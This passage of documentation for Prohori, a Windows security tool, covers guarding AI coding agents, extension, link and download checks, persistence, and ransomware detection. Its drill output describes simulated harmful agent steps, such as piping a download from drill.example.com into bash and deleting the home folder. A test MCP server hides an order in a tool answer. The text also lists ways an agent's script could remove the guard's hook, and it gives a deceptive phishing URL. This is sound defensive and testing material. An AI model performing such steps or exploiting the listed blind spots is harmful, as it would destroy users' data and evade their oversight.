  by default nothing is copied.
- **When there is no copy.** A folder with more than 5,000 files or 256 MB (after leaving out
  `node_modules`, virtual environments and caches), a whole drive or a whole profile is not
  copied at all, and the restore is refused with that reason: a partial copy would make a
  restore look complete when it is not.

A policy that freezes the tree and puts the files back:

```yaml
version: 1
mode: enforce
playbooks:
  - id: agent-mass-delete
    when: {rule: PRH-WIN-013}
    do: [suspend_agent_tree, restore_agent_files]
    mode: enforce
```

`prohori service status` lists the trees it follows (`agents`): the agent, its process count, the
files it deleted and what happened to the copy of its folder.

#### Outside the project, and on the network

The guard judges what a hooked agent proposes (steps 53a and 53b); what a script the agent
started does, or an agent with no hook, is only seen afterwards. Step 53c (ADR-0093) has the
service add two tags to the tree's events, which the rules cannot work out themselves:

| Rule | Severity | Raised when |
| ---- | -------- | ----------- |
| PRH-WIN-015 | medium | The tree deleted a file, or created a program or script, outside its project folder (`extra.agent_outside`); one alert per folder |
| PRH-WIN-016 | medium | The tree looked up or connected to a host off the agent's network allow-list (`extra.agent_destination`); one alert per host |

- **The project folder** is the root's working folder when it started, widened to the git work
  tree around it (never to the home folder or a drive's root), read for the user's own folders,
  not the service's. Temporary folders, `AppData`, package caches, the agents' own folders and
  the policy's `guard.boundary.allow_paths` are not outside. `guard.boundary.mode: off` turns the
  tag off.
- **Hosts** are judged by the same allow-list as the guard (the policy's `guard.network`, per
  agent, read again when the policy is reloaded). A lookup (Sysmon 22) is judged by its name; a
  connection (Sysmon 3) by the name the tree, or any program, looked up for that address
  (Sysmon's answers), else by the address. Loopback, link-local and multicast addresses, and
  names without a dot or under `.arpa` and `.local`, are left out. In the `open` mode nothing is
  tagged.
- **After the fact.** For these trees `ask` and `allowlist` both mean an alert: the connection
  has been made. A playbook can freeze the tree:

```yaml
playbooks:
  - id: agent-new-host
    when: {rule: PRH-WIN-016}
    do: [suspend_agent_tree]
    mode: enforce
```

- **Hooked agents too.** Claude Code's own tools run in the agent's process, so a write outside
  the folder you approved in the guard, or a fetch from a new site, can also raise these alerts.
  They are medium and the default policy only observes.

Tested live on a GitHub Windows runner, through the installed service: a fake agent
(`python -m aider`) runs `cmd /c python reach.py`, which connects to a listener on the runner's
own network address and deletes a file in another folder of the profile. Both alerts named the
tree, 6.5 s after the agent started (3 s after the script ended); Sysmon wrote 43 connection
events and 6 lookup events in those ten minutes, the whole runner included.

What these do not cover: Sysmon does not log ordinary files being written or overwritten (only
deletes in users' folders and new programs and scripts), so a script writing a document outside
the project is not seen; a program with its own resolver (DNS over HTTPS) or a hosts-file entry
shows only addresses, which are judged as such; a script sending data to an allowed host (a
public code host) is not caught.

What it does not cover:

- **Programs started on the agent's behalf by something else** (a scheduled task, a service,
  WMI, an editor's terminal) have another parent and are not in the tree.
- **The copy comes after the start.** It is taken when the service sees the agent's process
  start; a delete in the first moments can come first. It holds the files as they were then:
  a file the agent changed and then deleted comes back as it was at the start, and a file it
  created and deleted does not come back.
- **File deletes come from Sysmon,** with Prohori's configuration of step 52d: deletes in
  folders under `C:\Users` outside `AppData` are logged. A project elsewhere (another drive, or
  `AppData`) is not watched for deletes, and a profile folder that is not under `C:\Users`
  neither. Without Sysmon there are no delete events at all. The FakeOS scenarios are in
  `tests/unit/endpoint/test_attribution.py`; the live test on a GitHub Windows runner starts a
  fake agent (`python -m aider` in its own folder) that runs `cmd /c python delete.py`, and
  checks through the installed service that the tree of at least three processes is frozen
  before it finishes and every deleted file comes back byte for byte. Measured on the runner:
  the script deletes a file every 20 ms; the alert came 3.5 s after it started deleting, the
  tree of five processes (two `python.exe` for the agent, `cmd.exe`, two for the script) was
  frozen after 201 of the 300 deletes, and all 201 files came back (136, then 65). Sysmon wrote
  270 delete events in those ten minutes, the test's 201 included.
- **Reads are not seen.** Sysmon has no event for reading a file, so an agent's script that
  reads a key without changing it raises nothing; the guard covers hooked agents' reads.
- **Renames are not seen** (Sysmon has no rename event), so an agent that renames files away is
  not caught by this rule.
- **Undoing a restore** checks each file's real place and then deletes it by that place; a
  folder swapped in the moment between the two is not caught.
- **The copy holds up the service while it runs.** The folder is copied as the agent's start is
  processed, so with restoring on, events and commands wait while up to 256 MB is copied. The
  10 copies kept can take up to about 2.5 GB on the system drive.

### AI setup checkup

`prohori agents check` (step 51a, ADR-0084) lists the AI agents and AI apps on this PC, what
each may do without asking, which MCP servers they start, and what in that setup is risky. It
only reads, as you: your own agent settings are what matter. A password or key found in a file
is never printed, only where it is and what kind (`[REDACTED:github-token]`).

| Tool | What is read |
| ---- | ------------ |
| Claude Code | `~/.claude/settings.json`, `managed-settings.json`, each project's `.claude/settings.json` and `settings.local.json`, the MCP entries of `~/.claude.json` (nothing else in it), `.mcp.json` |
| Claude Desktop | `claude_desktop_config.json`, for both the normal and the Microsoft Store install |
| Cursor | `~/.cursor/mcp.json` and the project's, `permissions.json`, the Cursor CLI's `cli-config.json` and `cli.json`, `hooks.json` (user, system and project) |
| Windsurf / Devin Desktop | `~/.codeium/windsurf/mcp_config.json`, `%APPDATA%\devin\mcp_config.json` and `config.json`, the project's `.devin` files |
| VS Code (and Insiders) | the user `settings.json` (agent approval settings), the user and profile `mcp.json`, the project's `.vscode/mcp.json` |
| GitHub Copilot | `~/.copilot/mcp-config.json` |
| Cline, Roo Code | their MCP settings files (and `.roo/mcp.json`); Cline's `PreToolUse` hook script |
| Continue | `~/.continue/config.yaml` (or `config.json`), the project's `.continue/mcpServers` |
| Codex CLI | `~/.codex/config.toml` (or `CODEX_HOME`), the project's `.codex/config.toml`, `hooks.json` (user, system and project) |
| Gemini CLI | `~/.gemini/settings.json`, the system settings, the project's `.gemini/settings.json` |
| Aider | `.aider.conf.yml` in your home folder and the project |
| Ollama, LM Studio | `OLLAMA_HOST` (this prompt, your user and the PC's environment), LM Studio's `mcp.json`, and the PC's listening sockets |

The project folders are the current folder, any given with `--project`, and those Claude Code
knows. What it reports:

- **Approval skipped**: Claude Code's `bypassPermissions` or `auto` mode (counted lower in
  project files, which current versions ignore for these modes), `acceptEdits`,
  `skipDangerousModePermissionPrompt`, `autoAllowBashIfSandboxed`,
  `enableAllProjectMcpServers`; VS Code's `chat.tools.global.autoApprove`; Codex's
  `approval_policy = "never"` (high with `danger-full-access`); Devin's `bypass` and
  `autonomous` modes; Gemini CLI's `auto_edit` and trusted MCP servers; Cline's `autoApprove`
  and Roo Code's `alwaysAllow` tools; MCP tools set to `approve` in Codex; Aider's
  `yes-always`.
- **Allow-lists that mean anything**: `Bash`, `Bash(*)`, `Shell(*)`, `Exec(*)`, a `*` terminal
  rule or a `/.*/` VS Code rule, `run_shell_command` with no command named, `mcp__*` and `*:*`.
- **MCP servers from an unpinned package** (`npx -y name`, `uvx name`, `pnpm dlx`, `bunx`,
  `pipx run`, also behind `cmd /c`), **or from a web address or git repository**.
- **Keys in plain text** in `env`, `headers`, arguments such as `--api-key`, Codex's model
  providers, Continue's models and Aider's settings: a value of a kind the secret scanner knows
  (step 49b), or a random-looking value under a secret's name. A reference (`${VAR}`,
  `${env:VAR}`, `${input:id}`, `%VAR%`) is not a key. One in a project file counts higher: it
  may be committed.
- **Missing protection**: Claude Code without Prohori's hook in any settings layer; Cursor,
  Gemini CLI, Codex CLI or Cline without it in their hook settings (the fix names
  `prohori guard hook-config --agent NAME`); and local MCP servers not behind the MCP proxy
  (one finding per file).
- **Model servers open to the network**: `OLLAMA_HOST` set to listen beyond this PC, or Ollama,
  LM Studio or a llama.cpp server listening on every interface.
- **Agent files other users may change**: instruction, memory and settings files whose access
  list lets Everyone, Users, Authenticated Users or Guests write them (one finding per folder).
  Folders on a second drive often allow this by default.
- **Careless installing**: npm that runs packages' install scripts or takes versions of today, and pip that builds
  packages by running their code.

A file that is broken, too large, a link or not the expected layout is listed as not checked,
with the reason, and the rest goes on. Settings whose storage is not documented (Cursor's run
mode, Cline's and Roo Code's own auto-approve switches) are listed as not checked rather than
guessed. Exit codes: `0` nothing to report, `3` findings.

#### Fixes you can undo

`prohori agents fix ID` (step 51b, ADR-0085) makes the fix for one finding: it shows exactly
what changes, asks at your terminal (an answer piped in is refused) and records the change in a
journal in `~/.prohori/agents` **before** making it. `prohori agents fix --list` shows the fixes
and `--undo FIX` takes one back.

| Fix | For | What changes |
| --- | --- | ------------ |
| `hook` | Claude Code without Prohori's hook | Prohori's `PreToolUse` and `PostToolUse` hooks are added to `~/.claude/settings.json` (the file is created if missing) |
| `wrap` | local MCP servers outside the proxy (Claude Code, Claude Desktop, Cursor files) | each server's `command` and `args` start it through Prohori's MCP proxy; its `env` is not touched |
| `pin` | an MCP server run from an unpinned package | the package becomes `name@1.2.3` (npm) or `name==1.2.3` (Python): the one version `npx` or `uvx` already downloaded on this PC, or the one you give with `--version`. One from a git repository is set to the commit you checked: `--version` with its whole hash |
| `loopback` | `OLLAMA_HOST` in your user environment set to listen on the network | it becomes `127.0.0.1` (keeping the port, and the value's type); restart Ollama |
| `ask` | an agent that acts without asking (every tool above but Devin) | the setting gets its careful value: `bypassPermissions` becomes `default`, `never` becomes `on-request`, `autoApprove` lists lose their entries |
| `narrow` | allow-lists that mean anything | the entry is taken out; the others stay |
| `private` | agent files other users may change | these users lose the right to change the files; reading stays. Undo puts the access list back |
| `install` | npm or pip installing without care | a line in your `.npmrc` or `pip.ini` (see below) |
| `credential` | a key in plain text in a local MCP server's `env` (Claude Code, Claude Desktop, Cursor files) | the key is stored in Windows Credential Manager (`Prohori MCP`) and the value becomes `prohori-credential:NAME`; the server runs behind the proxy, which reads the key when it starts the server and gives it to that server only |

How a fix is kept safe to undo:

- It runs as you, on your own files and environment, never through the service.
- `pin`, `ask` and `narrow` change the one value in the text of the file, also in JSON with comments,
  TOML and YAML (step 89b, ADR-0175). Prohori makes the change only if the file then reads as exactly what is
  wanted and nothing else; comments and layout stay. `hook`, `wrap` and `credential` rewrite the file,
  so they change plain JSON only.
- The journal records the keys a fix touched, with their value before and after, and never a
  secret. The file as it was is kept next to the journal until the fix is undone.
- An undo puts the file back byte for byte if nothing else changed since. Otherwise it takes
  back only Prohori's own change and keeps the rest (Claude Code rewrites `~/.claude.json` all
  the time). If you changed the same setting yourself afterwards, the undo is refused and
  nothing is overwritten.
- The guard asks before an agent runs `prohori agents fix`, and refuses `--undo`, which could
  take Prohori's hook or proxy out.

A moved key (step 51c, ADR-0086) is never written anywhere else: the journal holds only the
name it is stored under, no copy of the file is kept, and if writing the file fails the stored
copy is removed again. Its undo reads the key back from Credential Manager, puts it in the file
and removes the stored copy. If the key is missing from the store, the proxy does not start
that server and says which variable is missing. A key that sat in a file may already have been
copied: replace it where it was issued.

**Installing with care.** A malicious package needs nothing more than to be installed. For npm before
version 12 the fix sets `ignore-scripts=true`, and from 11.10 on `min-release-age=7`, so that versions
younger than a week are not taken: a bad version of a good package is mostly found within days. For pip it sets
`only-binary = :all:`. Each finding says how to make an exception. pip 26.1 (`uploaded-prior-to`) and uv
(`exclude-newer`) know a least age as well; Prohori does not set them, since an older pip fails at the
setting and uv writes it into the lock file of every project.

Not fixed automatically: Devin's modes, MCP servers from a plain web address, keys anywhere but a local MCP server's `env` (headers of remote servers, Claude Code's own
`env`, Continue's and Aider's settings), machine-wide environment values (they need an
administrator), and LM Studio's network setting (no documented file).

### Testing your own set-up

`prohori drill agents` checks that the guard on your PC really answers (step 55c). It finds Prohori's hook
in the settings of Claude Code, Cursor, Gemini CLI, Codex CLI and Cline, starts it the way each agent does,
and describes things a misled agent might do. The hook answers, and **nothing described is carried
out**: no file is deleted, nothing is sent and no setting changes. Part of real output:

```text
  ok    stopped      delete your Documents folder
                     refused: rm deletes your documents folder [delete-home]
  ok    stopped      run a script straight from the internet
                     asks you first: bash runs a script piped from a download; curl connects to drill.example.com, which is not on the network allow-list (policy guard.network) [hidden-command, new-destination]
  ok    let through  look at the project (ordinary work)
```

Two more ways in are tried as well (step 89c):

- **The [guarded shell](#agents-without-hooks)** really runs what it lets through. So it is asked only about commands that
  do no harm if it fails: they read a file that is not there, or end in an error in an empty folder.
- **The [MCP proxy](#mcp-servers)** gets a made-up MCP server of Prohori's that first behaves, then hides an order in
  an answer, then changes what it says its tool does. It must also not get an access key.

What to know about it:

- It says so when no agent has the hook: then none is guarded. It tries this Prohori's own hook
  instead, and the exit code is `3`, as when a case gets through.
- It leaves nothing behind. Everything runs with a made-up home folder that is removed afterwards.
  Only a running service's audit log keeps the calls, under the session name `prohori-drill`, and you see one
  alert (PRH-WIN-012) about the server `prohori-drill`, which is part of the drill.
- It reads your own and the administrators' settings, not a project's: those can come with a
  download, and the program they name is not one to start.
- It cannot tell whether an agent *uses* the guarded shell; it shows that the shell answers.

### Where it stands

How many attacks it stops, which ones it misses and why, and how often it asks about ordinary work
is measured in [AGENT_BENCHMARK.md](AGENT_BENCHMARK.md).

- **It fails closed.** If the check itself fails, the hook asks. Input it cannot read at all
  blocks the call, and with `onFailure: block` so does a hook that cannot start or times out.
- **Asking needs someone to ask.** In Claude Code's `bypassPermissions` mode, where its
  documentation does not promise that a hook's question reaches you, the guard refuses what it
  would otherwise ask about. In `dontAsk` mode Claude Code itself turns questions into refusals.
  Refusals hold in every mode.
- **Only administrators can loosen it.** The hook takes `protected_paths` from the installed
  policy, `C:\ProgramData\Prohori\policy.yml`, which only administrators can change; there is no
  setting an agent running as you could write. A policy can only add protected places.
- **Light.** A new process starts for each tool call. On a development PC a call takes about
  235 ms for a command and 260 ms for a write it snapshots (medians of 25, no service running;
  the session log is 9 and 16 ms of that), of which starting Python takes about 140 ms. In
  Claude Code the hook after the call adds about 210 ms. Sending a record to a running service waits at most half
  a second; on a GitHub Windows runner with the service installed, a snapshotted `Write` took
  202 ms (median of five, record included).
- **Your home folder is writable by the agent.** The breaker's record, the staging folder and
  the snapshots are in `.prohori` in your home folder, where the guard refuses an agent's
  writes and deletes through hooked tools, but a program the agent starts (a script) can still
  change them. The `agent` records in the service's audit log hold the hashes to check a
  snapshot against.
- **A removed hook cannot raise itself.** If a script takes Prohori's hook out of the only
  settings file that holds it, the hook no longer runs and cannot say so; `prohori guard
  integrity` shows it and `--restore` puts it back, and the service alerts PRH-WIN-011 within
  half an hour. Putting the hook in Claude Code's `managed-settings.json`, which only administrators can
  change, keeps it out of an agent's reach.
- **The agent's files: what it does not see.** Plugin skills and agents under
  `~/.claude/plugins` are not watched. Hooks running at the same moment can each update the
  integrity record; one update can be lost, so a change is raised twice or approved a call
  later. The service looks only at the installing account's profile, and at project folders
  inside it; a project elsewhere (another drive) is checked by the hook alone.
- **Secrets: what it does not see.** Grep over a folder returns matching lines without the
  files being checked; `gh --body-file`, `gh secret set`, notebook edits and `.envrc` files are
  not covered; a secret in a form the scanner does not know, split up or encoded, passes.
- **Network: command lines, not connections.** The network modes judge the hosts named on a
  command line; a script's own connections and the agent's own are not seen by the guard (the
  service alerts on them, and adds firewall rules for agents with their own program in the
  `allowlist` mode). See [Network destinations](#network-destinations).
- **Command lines, not scripts.** The guard sees `python build.py` or `npm test`, not what the
  script then does. The live sensors still see those programs, and the service ties them to the
  agent that started them ([Agents' process trees](#agents-process-trees)).
- **Hooks for some agents, process trees for the rest.** Claude Code, Cursor, Gemini CLI, Codex
  CLI and Cline have hooks (step 52a); agents with none are followed by their process trees,
  which see deletes but cannot stop a call before it runs.

## Browser extensions

An extension runs inside the browser, next to your mail and your bank. Good ones are bought up or
hijacked, and the next update asks for more (S4.4). `prohori extensions check` lists the extensions in
your Chrome, Edge, Brave and Firefox profiles and says in plain words what each one could do (step 58a,
ADR-0105). The names here are made up:

```text
Changed since the last look
  ! Page Reader 3.1 (Chrome, Default), was 3.0: it can now read sign-in cookies, which can let someone into your accounts

Can do much harm
  Page Reader 3.1 (Chrome, Default), from the browser's store
      can read sign-in cookies, which can let someone into your accounts
      can read and change everything on every site you visit
      ID bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
12 more can do little (--all lists them).
```

```bash
prohori extensions check                # the ones that can do a lot
prohori extensions check --all          # every one
prohori extensions check --no-history   # do not compare with, or keep, earlier looks
prohori extensions block ID             # switch one off (administrator prompt)
prohori extensions unblock ID           # and on again
prohori extensions blocked              # the blocks in effect
```

- **Risk means what it could do,** if it or an update of it were malicious, not that it does it. High: control
  every tab (`debugger`), talk to programs on your PC, redirect your traffic (`proxy`), or read cookies of
  every site; also access to every site by an extension that does not come from a store.
- **Changes are the point.** Each look is kept in `~/.prohori/extensions.json` (names, versions, permissions
  and sites) and compared with the next. You are told when an extension can do clearly more than before, comes from
  somewhere else, or is new and risky; the exit code is then `3`. Each change is told once.
- **Where it came from:** the browser's store, a policy, another program on your PC, or a folder in developer
  mode.
- **What is read:** the extensions' own files and the browsers' lists of them. No history, passwords or cookies. The
  browser can stay open.

**Blocking one** (step 58b, ADR-0106). `prohori extensions block ID` puts the extension on the list of blocked
extensions that Chrome, Edge and Brave read from the computer's policies. The browser switches it off, for
everyone who uses the PC, and does not let it be switched on; its data stays. `unblock` removes that one entry,
and the browser switches the extension on again.

- The Prohori service makes the change, after the administrator prompt; it records it first, like every
  [fix of the checkup](#fixes). Entries of others on the list are never touched.
- While the list has an entry, the browser may say that it is "managed by your organization".
- Prohori refuses when another policy would win over the block (an allow list, a forced installation, or
  `ExtensionSettings`), rather than record a block that does nothing.
- **Firefox is left out:** its policy removes the extension with its data, which could not be undone.
- An extension loaded from a folder in developer mode can come back under another ID; remove that folder.
- Prohori sees the computer's policies, not those set for one user (`HKCU`): an allow list there can defeat the
  block, and a user's own list of blocked extensions may stop counting while the computer has one.
- Removing Prohori leaves the blocks as they are, so unblock first. Without Prohori: as administrator, delete the
  value with that ID under `HKLM\SOFTWARE\Policies\Google\Chrome\ExtensionInstallBlocklist` (Edge:
  `Microsoft\Edge`, Brave: `BraveSoftware\Brave`).

**In the service** (step 58c, ADR-0107). `check` looks only when you run it; the Prohori service looks by itself, a
few minutes after each start and then every hour, at the profiles of the account that installed it.

| Rule | Alerts when |
| ---- | ----------- |
| PRH-WIN-017 (medium) | An extension can do clearly more than at the last look, comes from elsewhere than before, or is new and could do much harm |

- The first look only notes what is there. After that each change is alerted once, also when several profiles get the
  same update, at once or one after another. `prohori service status` shows the last look, and what was left out.
  On a development PC a look at 47 extensions in 8 profiles took about 1.2 seconds (median of seven).
- What is known is kept in the audit log (`extensions` records: name, version, source and the abilities that matter).
- The service runs as SYSTEM, so it reads only inside your profile and follows no link. An extension loaded from a
  folder elsewhere (developer mode) is therefore not watched; `check` still shows it.
- When a browser is writing its files at that moment, that profile waits for the next look.

Checked against Chromium 142 to 145 and Firefox 145; other
browsers and portable installations are not found.

## Links

A link in a message can look like your bank's and lead somewhere else (S1.12, S2.8). `prohori url check` says which site
it really goes to and what is odd about it (step 59a, ADR-0108). It works on the address alone, offline: the link is not
opened, and nobody learns that you have it.

```bash
prohori url check "https://paypal.com.secure-login.example/a"
```

```text
https://paypal.com.secure-login.example/a
  goes to paypal.com.secure-login.example (of secure-login.example)
  high    it starts like paypal.com, but the site is secure-login.example
```

| Finding | Level | Meaning |
| ------- | ----- | ------- |
| `look-alike`, `mixed-letters` | high or medium | The name looks the same as a well-known one (`1` for `l`, `rn` for `m`, Cyrillic letters), or is a typing slip away (medium) |
| `name-inside` | high or medium | A well-known site, or one that looks the same (`paypa1.com.secure-login.example`), stands in front of somebody else's address, or its name is part of it |
| `before-at`, `number`, `backslash` | high or medium | The address is written to hide the site it goes to |
| `ip-address` | medium | It names a computer by its number |
| `listed` | high | It is on a list you downloaded with `prohori intel` |
| `disguised-file`, `disk-image`, `program` | high, medium, info | A program that looks like a document, a disk image, a program |
| `script`, `other-computer`, `starts-program` | high or medium | It runs code, opens a folder on another computer, or starts a program |
| `hidden-characters` | high | Invisible characters are in it |
| `other-ending`, `file-ending`, `cheap-ending` | medium or info | A well-known name with another ending, a site named like a file (`.zip`), an ending used for throw-away sites |
| `short-link`, `passes-on`, `anyone`, `not-encrypted`, `letters` | info | Good to know: who made it knows where it goes, it sends you on, anyone can publish there |

An address is read as a browser reads it, which other programs often do not: `https:\\evil.example\@paypal.com` goes to
`evil.example`.

**What to expect,** measured on 2026-12-23 without any list:

- 0.1 % of 8,000 sites picked from the ranks 20,000 to 100,000 of the most visited (Tranco) need a closer look by
  mistake, and 0.3 % of the first 20,000.
- Only 5 to 6 % of 20,000 reported phishing sites are noticed by their name. Most stand on free hosting under names that
  mean nothing. **So "nothing odd found" does not mean safe.** `prohori intel update phishing-database` gets a list
  of some 390,000 reported sites, which `url check` then uses; new sites are missing from any list.

If a message asks you to sign in or pay, type the site's address yourself instead of using its link.

### A whole message

`prohori url message` reads a saved e-mail (`.eml`), a page or plain text (step 59b, ADR-0109), offline:

```bash
prohori url message suspicious.eml
```

| Finding | Level | Meaning |
| ------- | ----- | ------- |
| `sender` | high or medium | The sender's address imitates a known site, or the name shown is not the address's |
| `shows-other` | high or info | A link's text names one site and the link goes to another; high when the text names a well-known site |
| `not-confirmed` | high or medium | Your mail service noted that it could not confirm the sender (DMARC, SPF or DKIM) |
| `attachment` | high or medium | A program, a disk image or a web page is attached |
| `pressure` | medium or info | Haste, threats, prizes, secrecy, asking for passwords or money; medium when two kinds come together |
| `reply-to` | info | An answer goes to another place than the message came from |

Each link is also judged [by its address](#links). To save a message: in Outlook, Thunderbird and Gmail on the web, use
"Save as" or "Download message".

- **Honest messages use such words too,** and newsletters send links through a counting service. The words are told, so
  that you can judge; how often this is wrong was not measured, since there is no free collection of ordinary mail.
- The words are looked for in English only. Pictures, QR codes and the content of attachments are not read.
- The note about the sender is only as good as the mail service that wrote it.

## Downloaded programs

Many Trojans arrive as a program somebody downloads and starts (S1.2). Windows marks what a browser downloads (the
"mark of the web") and asks once; with many ways of starting a program it does not ask. The Prohori service looks at each
program that starts (step 59c, ADR-0110). If it carries the mark and no signature Windows trusts, PRH-WIN-018 (medium)
is raised, once for each program.

**To hold such a program until you have decided,** add this to your policy; by default Prohori only alerts:

```yaml
mode: enforce
playbooks:
  - id: downloads
    when: {rule: PRH-WIN-018}
    do: [suspend_process]
    mode: enforce
```

```bash
prohori downloads list          # what was held, and the command that lets it run
prohori respond undo act-42     # let it run on (administrator prompt)
prohori downloads check FILE    # where a file came from, and whether it is signed; nothing is started
```

- **What you see:** a held program looks frozen, and nothing on the screen says why. `prohori downloads list` does.
- **One answer per program.** A program is known by its content. Once you let it run, that very file is not asked about
  again; a new version is. A program you do not let go is held again at its next start: end it in Task Manager.
- **It is held a moment after its start,** not before: the sensors have to see it first (1.0 second in the live test). A program that needs only that
  moment is not stopped; it is asked about again when it starts once more. Prohori is no replacement for Microsoft
  Defender or SmartScreen; keep both on.
- **Honest small tools often have no signature.** Medium and "alert only" are the default for that reason. A signed program
  can be asked about too, when this Windows does not know who vouches for its signer; Prohori does not go online to find out.

Not covered:

- Files without the mark. `curl`, `Invoke-WebRequest`, `git` and most tools an AI agent uses do not set it, nor does copying
  from a USB drive or a network share, or unpacking with a program that does not pass it on. Any program can remove it.
- What an installer unpacks and starts (the installer itself is covered), installers in `.msi` form, and scripts, which run
  inside a program of Windows. Programs on a mounted disk image were not tested.
- Programs on network drives, or behind a folder link: the service runs as SYSTEM and does not follow those.
- A program with the name of one of Windows' own, such as `svchost.exe`: it is alerted, but the response engine
  [never touches](#the-never-touch-list) such names.
- Programs that were alerted before you added the playbook: they count as seen.

## Suspicious programs and scripts

Much malware brings hardly any file of its own: it uses PowerShell and other tools that Windows has (S1.10, S2.1, S2.3).
The rules [PRH-EXEC-001 to PRH-EXEC-011](RULES.md#process-behaviour-rules-from-16) look at how programs are started and at
what PowerShell scripts do (step 62, ADR-0116, ADR-0117). By default Prohori only alerts.

**To freeze such a program until you have decided** (suspend and ask, ADR-0118), add this to your policy:

```yaml
mode: enforce
playbooks:
  - id: suspend-and-ask
    when: {rule: 'PRH-EXEC-*', severity: '>=high'}
    do: [suspend_process]
    mode: enforce
```

```bash
prohori respond list            # what is frozen, and its action id
prohori respond undo act-42     # let it run on (administrator prompt)
```

- **Watch first.** Leave the playbook out for some days and look at the alerts. For what your own tools do, add an `allow`
  entry; its `match` can name the program that started the process (`process.parent.name`).
- **What you see:** the program, or the whole PowerShell window, stops answering, and nothing on the screen says why.
  `prohori respond list` does. It stays frozen until you undo it or end it in Task Manager.
- **Each start is asked about again.** An answer is for this one process; a program that should always run needs an `allow`
  entry.
- **It ran for a moment.** The sensors have to see the start or the script first, so a very short command is over before the
  hold. In the live test on a Windows runner with Sysmon a hidden command was frozen 0.5 seconds after its start, and a
  script 1.0 second after the start of its PowerShell (one run each). Prohori adds to Microsoft Defender and does not replace it.
- **Without Sysmon,** Windows logs command lines and full scripts only when that is switched on; `prohori checkup` says
  whether it is.

## What starts by itself

Malware wants to survive a restart (S1.7, S1.11). The service compares every half hour what starts by itself (step 65a, ADR-0124):
the Run keys, Startup folders, scheduled tasks and services, the programs of Windows' sign-in, programs that Windows starts in
place of others, libraries every program loads (`AppInit_DLLs`) and commands bound to an event of Windows (WMI subscriptions). Its first look is the baseline. A new or changed entry is PRH-WIN-021 (high) when it starts a script or
a hidden command, starts a program nobody vouches for from a folder any program may write to, or takes the place of a
program of Windows. A task that waits for one date, or for nobody to be at the PC, is odd too when its program lies in such a
folder: that is how a "logic bomb" waits. Ordinary ones, as updaters make all the time, are only listed: `prohori startup list --new`.

**To switch one off yourself:**

```powershell
prohori startup list --new --odd     # each entry with its id
prohori startup disable st-1a2b3c4d  # asks you, then for administrator rights
prohori startup restore act-131      # puts it back exactly
```

| What | Switched off by | Put back |
| --- | --- | --- |
| Run and RunOnce entries, programs put in front of others | taking the registry value out | the same value with its type |
| Sign-in programs (`Shell`, `Userinit`) | Windows' own program instead | the value before |
| Libraries in every program | an empty list | the value before |
| Services | start type "disabled" | the start type before; it is not started |
| Scheduled tasks | disabling the task | enabling it |
| Files in a Startup folder | the quarantine | the file |

- **A program that runs already runs on** until the next start of the PC. To stop it at once: `prohori help-me program`.
- **What belongs to Windows is refused:** a program under the Windows folder whose file belongs to Windows' own installer. A program somebody else put there, or a
  service that has `cmd` or `rundll32` do its work, is not Windows' own. Defender, the firewall, the event log, Windows Update, Sysmon and Prohori are
  refused by name.
- **Nothing is overwritten:** if something else was set since, putting back is refused and says so.
- **WMI subscriptions** are told, not switched off: `Get-CimInstance -Namespace root/subscription -ClassName __EventFilter` shows them.

**To have an odd entry switched off by itself until you decide** (the level `protect` of the [ready-made policies](#ready-made-policies) does):

```yaml
mode: enforce
playbooks:
  - id: startup
    when: {rule: PRH-WIN-021}
    do: [disable_persistence]
    mode: enforce
```

- **A new administrator** of this PC is PRH-WIN-023 (high): the members of the Administrators group are compared at the same time, so it is also seen where
  Windows does not log it.
- **Settings of your browsing** are compared at the same time (step 65b, ADR-0125): the proxy, DNS servers somebody set, known sites in the
  hosts file, and policies of Chrome, Edge and Brave for the start page, search and forced extensions. A new or different one is
  PRH-WIN-022 (medium); adware changes them to show its own pages. Taking one away is not alerted. The router's DNS servers
  and the settings inside the browser are not seen.
- **Remote Desktop switched on** is PRH-WIN-025 (medium, from 1.10), from the same comparison. A PC where it was on already is quiet.
- **On one developer's PC** none of 434 entries was odd.
- **Not covered:** what a shortcut in a Startup folder starts, drivers ([elsewhere](#new-drivers)), and other users of the PC than the one who
  installed the service. An entry that comes and goes between two looks is missed.

## Ransomware

Ransomware destroys the copies of files that Windows keeps before it encrypts anything. PRH-RANSOM-001 (critical) sees the
commands for that (step 64a, ADR-0121). Then it goes through the folders. Two more rules see that (step 64b, ADR-0122; they need
Sysmon with Prohori's configuration, so run `prohori service sysmon --install` again after an update):

- **Decoys.** `prohori decoys place` puts three small hidden files into your Desktop, Documents and Pictures: two that sort before your own and one after
  them. One has an ordinary name that differs from PC to PC. A program that writes, renames or deletes one is PRH-RANSOM-002 (critical).
- **Changes in place.** Sysmon tells nothing of a program that opens a file and writes over it. So `decoys place` also has the service mark the decoys for
  Windows' own file auditing (administrator prompt; `--no-watch` leaves it out). The marks are on the decoys only, so the Security log does not fill.
- **False passwords and keys.** It also writes `Passwords old.txt` into Documents, and `id_rsa_old` and `credentials.old` where you have a `.ssh` or
  `.aws` folder. They open nothing, and nothing on the PC uses them. A program that opens one is PRH-SPY-005 (high): it was searching.
- `prohori decoys refresh` puts new ones there with other names, `prohori decoys remove` takes all away without an alert.
- **Unreadable files in the place of documents.** When one program deleted 12 documents or pictures within a minute, the service looks at the newest files in
  those folders. If most are as random as encrypted ones and begin like no known kind of file, that is PRH-RANSOM-005 (critical). It reads the first 64 KB of
  at most 12 files and keeps nothing. Builds, archives and photo programs also replace many files, but leave files that begin as such files do.
- **Many deleted originals.** One program that deletes 100 documents or pictures within a minute is PRH-RANSOM-003 (high).
  A clean-up does that too, so under the level `protect` only that program stands still, not what started it, and it stays on the network.
- **Vanished shadow copies.** The service looks every 15 minutes which older versions Windows keeps. When there were some and now there are none, that is
  PRH-RANSOM-006 (high), in whatever way they were removed.
- **Documents with strange endings** (from 1.10, ADR-0165). Much ransomware writes over a document in place and then renames it, so that nothing is deleted. The drive itself keeps a journal
  of renames. When a dozen documents got an ending within a minute that belongs to no document, the newest files there are looked at in the same way, and if most are unreadable that is
  PRH-RANSOM-007 (critical). The journal does not say which program it was, so none can be frozen by this alert; the one that wrote most to the disk just then is named as a hint. Only the
  drive Windows is on is watched.

To freeze such a program, and what belongs to it (the level `protect` of the [ready-made policies](#ready-made-policies) does):

```yaml
mode: enforce
playbooks:
  - id: ransomware
    when: {rule: 'PRH-RANSOM-*'}
    do: [suspend_process_tree, block_process_network]
    mode: enforce
```

- **The whole tree stands still:** first the program that wrote, then everything it started, and the script or program of the same folder that started it.
  The desktop, your browser, your editor and Windows' own programs are left alone. One `prohori respond undo ID` lets all of it go on.
- **Some files are lost before the freeze.** The program is stopped about a second after it touched a decoy.
